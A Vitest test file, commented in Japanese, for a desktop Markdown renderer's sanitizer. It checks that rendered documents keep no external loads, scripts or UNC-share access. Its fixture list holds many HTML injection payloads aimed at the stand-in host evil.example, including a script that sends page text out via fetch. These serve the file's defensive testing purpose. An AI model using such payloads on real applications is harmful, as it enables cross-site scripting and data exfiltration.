/**
 * 外部通信禁止（必須テスト）：Markdown の描画結果に、外部へ通信する要素・属性が残らないこと。
 * 文書に悪意のある HTML や外部画像が含まれていても、表示しただけで外部へアクセスしてはならない。
 */
import { describe, it, expect } from 'vitest';
import { renderDoc, isExternalUrl, isLocalResourceUrl, sanitize } from '../src/lib/markdown/render';
import { imageResolver, resolveLocalPath } from '../src/lib/api';

const resolveImage = (src: string) => `http://asset.localhost/${encodeURIComponent('C:\\Docs\\' + src)}`;

function html(md: string): HTMLElement {
  const r = renderDoc(md, { resolveImage });
  const root = document.createElement('div');
  for (const b of r.blocks) root.append(b.el);
  return root;
}

/** 自動で読み込みが発生しうる属性（a[href] はクリック時のみ・承認制なので除く） */
const LOADING_ATTRS = ['src', 'srcset', 'poster', 'data', 'action', 'formaction', 'background', 'xlink:href', 'href', 'ping', 'manifest', 'codebase', 'cite', 'longdesc', 'lowsrc', 'dynsrc'];

function assertNoExternalLoads(root: HTMLElement) {
  for (const el of root.querySelectorAll('*')) {
    for (const attr of Array.from(el.attributes)) {
      const name = attr.name.toLowerCase();
      if (name.startsWith('on')) throw new Error(`イベント属性が残っています: <${el.tagName} ${name}>`);
      if (name === 'style' && /url\s*\(/i.test(attr.value)) throw new Error(`style の url() が残っています: ${attr.value}`);
      if (el.tagName === 'A' && name === 'href') continue;
      if (LOADING_ATTRS.includes(name) && isExternalUrl(attr.value) && !isLocalResourceUrl(attr.value)) {
        throw new Error(`外部 URL を読み込む属性が残っています: <${el.tagName} ${name}="${attr.value}">`);
      }
    }
    if (el.tagName === 'A' && el.hasAttribute('ping')) throw new Error('a[ping] が残っています');
  }
  for (const tag of ['script', 'iframe', 'frame', 'object', 'embed', 'link', 'meta', 'base', 'style', 'form', 'applet', 'portal']) {
    expect(root.querySelector(tag), `<${tag}> が残っています`).toBeNull();
  }
}

describe('Markdown 描画のサニタイズ（外部通信の防止）', () => {
  it('外部画像（Markdown 記法）は読み込まずプレースホルダにする', () => {
    const root = html('![図](https://example.com/a.png)\n\n![図2](//cdn.example.com/b.png)\n\n![図3](HTTP://EXAMPLE.COM/c.png)');
    expect(root.querySelectorAll('img')).toHaveLength(0);
    expect(root.querySelectorAll('.ext-blocked').length).toBe(3);
    assertNoExternalLoads(root);
  });

  it('ローカル画像は asset プロトコル（アプリ内部）に変換する', () => {
    const root = html('![ローカル](images/a.png)');
    const img = root.querySelector('img')!;
    expect(img.getAttribute('src')).toMatch(/^http:\/\/asset\.localhost\//);
  });

  it('生 HTML の外部参照・スクリプトを除去する', () => {
    const attacks = [
      '<img src="https://evil.example/x.png">',
      '<img srcset="https://evil.example/x.png 2x">',
      '<img src="x" onerror="fetch(\'https://evil.example\')">',
      '<script>fetch("https://evil.example/?d="+document.body.innerText)</script>',
      '<script src="https://evil.example/x.js"></script>',
      '<iframe src="https://evil.example/"></iframe>',
      '<object data="https://evil.example/x.swf"></object>',
      '<embed src="https://evil.example/x">',
      '<link rel="stylesheet" href="https://evil.example/x.css">',
      '<link rel="prefetch" href="https://evil.example/">',
      '<link rel="dns-prefetch" href="//evil.example">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
      '<base href="https://evil.example/">',
      '<style>@import url("https://evil.example/x.css"); body{background:url(https://evil.example/bg)}</style>',
      '<div style="background-image:url(https://evil.example/bg.png)">bg</div>',
      '<video src="https://evil.example/v.mp4" poster="https://evil.example/p.png"></video>',
      '<audio src="https://evil.example/a.mp3"></audio>',
      '<video><source src="https://evil.example/v.mp4"></video>',
      '<picture><source srcset="https://evil.example/p.webp"><img src="https://evil.example/p.png"></picture>',
      '<svg><image href="https://evil.example/i.png"></image></svg>',
      '<svg><image xlink:href="https://evil.example/i.png"></image></svg>',
      '<svg><use href="https://evil.example/s.svg#a"></use></svg>',
      '<form action="https://evil.example/"><input name="q"><button formaction="https://evil.example/">go</button></form>',
      '<a href="https://example.com/" ping="https://evil.example/ping">link</a>',
      '<table background="https://evil.example/bg.png"><tr><td>x</td></tr></table>',
      '<input type="image" src="https://evil.example/i.png">',
      '<body onload="alert(1)">',
      '<math><mi xlink:href="https://evil.example/">x</mi></math>',
      '<a href="javascript:alert(1)">js</a>',
    ];
    for (const a of attacks) {
      const root = html(`本文\n\n${a}\n\n後続`);
      try {
        assertNoExternalLoads(root);
      } catch (e) {
        throw new Error(`${a}\n→ ${(e as Error).message}\n${root.innerHTML}`);
      }
      for (const link of root.querySelectorAll('a[href]')) expect(link.getAttribute('href')).not.toMatch(/^\s*javascript:/i);
    }
  });

  it('sanitize 単体でも外部読み込みを除去する', () => {
    const div = document.createElement('div');
    div.innerHTML = sanitize('<p>a<img src="https://evil.example/x.png">b</p><iframe src="https://e.example"></iframe>');
    assertNoExternalLoads(div);
  });

  it('リンクは別ウィンドウ指定（target）を持たず、クリック時に承認フローを通る', () => {
    const root = html('[外部](https://example.com/) と <a href="https://example.com/" target="_blank">生HTML</a>');
    for (const a of root.querySelectorAll('a')) {
      expect(a.hasAttribute('target')).toBe(false);
      expect(a.getAttribute('rel') ?? '').toMatch(/noopener/);
    }
  });

  it('isExternalUrl', () => {
    expect(isExternalUrl('https://a.example/')).toBe(true);
    expect(isExternalUrl('//a.example/x')).toBe(true);
    expect(isExternalUrl('  HTTP://A.EXAMPLE')).toBe(true);
    expect(isExternalUrl('images/a.png')).toBe(false);
    expect(isExternalUrl('./a.png')).toBe(false);
    expect(isExternalUrl('data:image/png;base64,AA')).toBe(false);
  });
});

describe('Markdown 描画（ブロックと行番号）', () => {
  it('ブロックごとに元の行番号を持つ', () => {
    const r = renderDoc('# 見出し\n\n段落1\n段落1続き\n\n- a\n- b\n');
    expect(r.blocks.map((b) => [b.type, b.lineStart, b.lineEnd])).toEqual([
      ['heading', 1, 1],
      ['paragraph', 3, 4],
      ['bullet_list', 6, 7],
    ]);
    expect(r.headings[0]).toMatchObject({ level: 1, text: '見出し', line: 1 });
  });

  it('Mermaid コードブロックは描画待ちのプレースホルダになりソースを保持する', () => {
    const r = renderDoc('```mermaid\ngraph TD\nA-->B\n```\n');
    expect(r.blocks).toHaveLength(1);
    expect(r.blocks[0].mermaid).toContain('A-->B');
    expect(r.blocks[0].el.classList.contains('mermaid-block')).toBe(true);
    expect(r.blocks[0].el.querySelector('pre.mermaid-src')?.textContent).toContain('A-->B');
  });

  it('タスクリストをチェックボックス表示にする', () => {
    const r = renderDoc('- [ ] 未完了\n- [x] 完了\n');
    const el = r.blocks[0].el;
    expect(el.querySelectorAll('.task-box')).toHaveLength(2);
    expect(el.querySelectorAll('.task-box.done')).toHaveLength(1);
  });
});

describe('ほかのサーバーの共有（UNC パス）へは接続しない', () => {
  const docPath = 'C:\\Docs\\a.md';
  const uncDoc = '\\\\srv\\share\\docs\\a.md';

  it('resolveLocalPath：別の共有は null、同じ共有は許す', () => {
    expect(resolveLocalPath('C:\\Docs', '\\\\host\\share\\x.png')).toBeNull();
    expect(resolveLocalPath('C:\\Docs', '//host/share/x.png')).toBeNull();
    expect(resolveLocalPath('C:\\Docs', '\\\\host@80\\share\\x.png')).toBeNull();
    expect(resolveLocalPath('C:\\Docs', '%5C%5Chost%5Cshare%5Cx.png')).toBeNull();
    expect(resolveLocalPath('C:\\Docs', '\\\\?\\UNC\\host\\share\\x.png')).toBeNull();
    expect(resolveLocalPath('C:\\Docs', '\\\\.\\pipe\\x')).toBeNull();
    expect(resolveLocalPath('C:\\Docs', 'img/x.png')).toBe('C:\\Docs\\img\\x.png');
    expect(resolveLocalPath('\\\\srv\\share\\docs', 'img/x.png')).toBe('\\\\srv\\share\\docs\\img\\x.png');
    expect(resolveLocalPath('\\\\srv\\share\\docs', '\\\\SRV\\Share\\other\\x.png')).toBe('\\\\SRV\\Share\\other\\x.png');
    expect(resolveLocalPath('\\\\srv\\share\\docs', '\\\\srv\\other\\x.png')).toBeNull();
    // .. で共有より上へは出ない
    expect(resolveLocalPath('\\\\srv\\share\\docs', '../../../evil/share/x.png')).toBe('\\\\srv\\share\\evil\\share\\x.png');
    expect(resolveLocalPath('C:\\Docs', '../../x.png')).toBe('C:\\x.png');
  });

  it('画像の解決：UNC は表示しない', () => {
    const r = imageResolver(docPath);
    expect(r('\\\\host\\share\\x.png')).toBeNull();
    expect(r('file:\\\\host\\share\\x.png')).toBeNull();
    expect(r('file://host/share/x.png')).toBeNull();
    expect(r('file:///C:/Docs/x.png')).not.toBeNull();
    expect(r('img/x.png')).not.toBeNull();
    expect(imageResolver(uncDoc)('img/x.png')).not.toBeNull();
    expect(imageResolver(uncDoc)('\\\\other\\share\\x.png')).toBeNull();
  });

  it('生 HTML の <img src="\\\\host\\…"> は読み込まない', () => {
    const resolveImage = imageResolver(docPath);
    for (const src of ['\\\\host\\share\\x.png', '\\\\host@80\\share\\x.png', '/\\host\\share\\x.png', '\\/host/share/x.png']) {
      const r = renderDoc(`<img src="${src}">\n\n![x](${src.replace(/\\/g, '\\\\')})\n`, { resolveImage });
      const root = document.createElement('div');
      for (const b of r.blocks) root.append(b.el);
      for (const img of root.querySelectorAll('img')) expect(img.getAttribute('src'), src).toBeNull();
    }
  });

  it('文書に直接書かれた asset の URL は読み込まない（Tauri がパスに戻してつなぐため）', () => {
    const resolveImage = imageResolver(docPath);
    const urls = [
      'http://asset.localhost/%5C%5Chost%5Cshare%5Cx.png',
      'http://asset.localhost/\\\\host\\share\\x.png',
      'https://asset.localhost/%5C%5Chost%5Cshare%5Cx.png',
      'HTTP://ASSET.LOCALHOST/%5C%5Chost%5Cshare%5Cx.png',
      'http://asset.localhost:80/%5C%5Chost%5Cshare%5Cx.png',
      'asset://localhost/%5C%5Chost%5Cshare%5Cx.png',
      // 許可範囲の中のパスでも、文書に直接書かれたものは通さない
      'http://asset.localhost/C%3A%5CDocs%5Cx.png',
    ];
    for (const u of urls) {
      const r = renderDoc(`<img src="${u}">\n\n<video src="${u}" poster="${u}"></video>\n\n<p background="${u}">x</p>\n`, { resolveImage });
      const root = document.createElement('div');
      for (const b of r.blocks) root.append(b.el);
      for (const el of root.querySelectorAll('img, video, p')) {
        for (const a of ['src', 'poster', 'background']) expect(el.getAttribute(a), `${el.tagName} ${a} ${u}`).toBeNull();
      }
      const div = document.createElement('div');
      div.innerHTML = sanitize(`<img src="${u}">`);
      expect(div.querySelector('img')!.getAttribute('src'), u).toBeNull();
    }
  });

  it('アプリが解決したローカル画像は、Markdown の書き方でも生 HTML でも表示する', () => {
    const r = renderDoc('![a](img/a.png)\n\n<img src="img/b.png">\n', { resolveImage });
    const root = document.createElement('div');
    for (const b of r.blocks) root.append(b.el);
    const srcs = Array.from(root.querySelectorAll('img')).map((i) => i.getAttribute('src'));
    expect(srcs).toEqual([resolveImage('img/a.png'), resolveImage('img/b.png')]);
  });
});
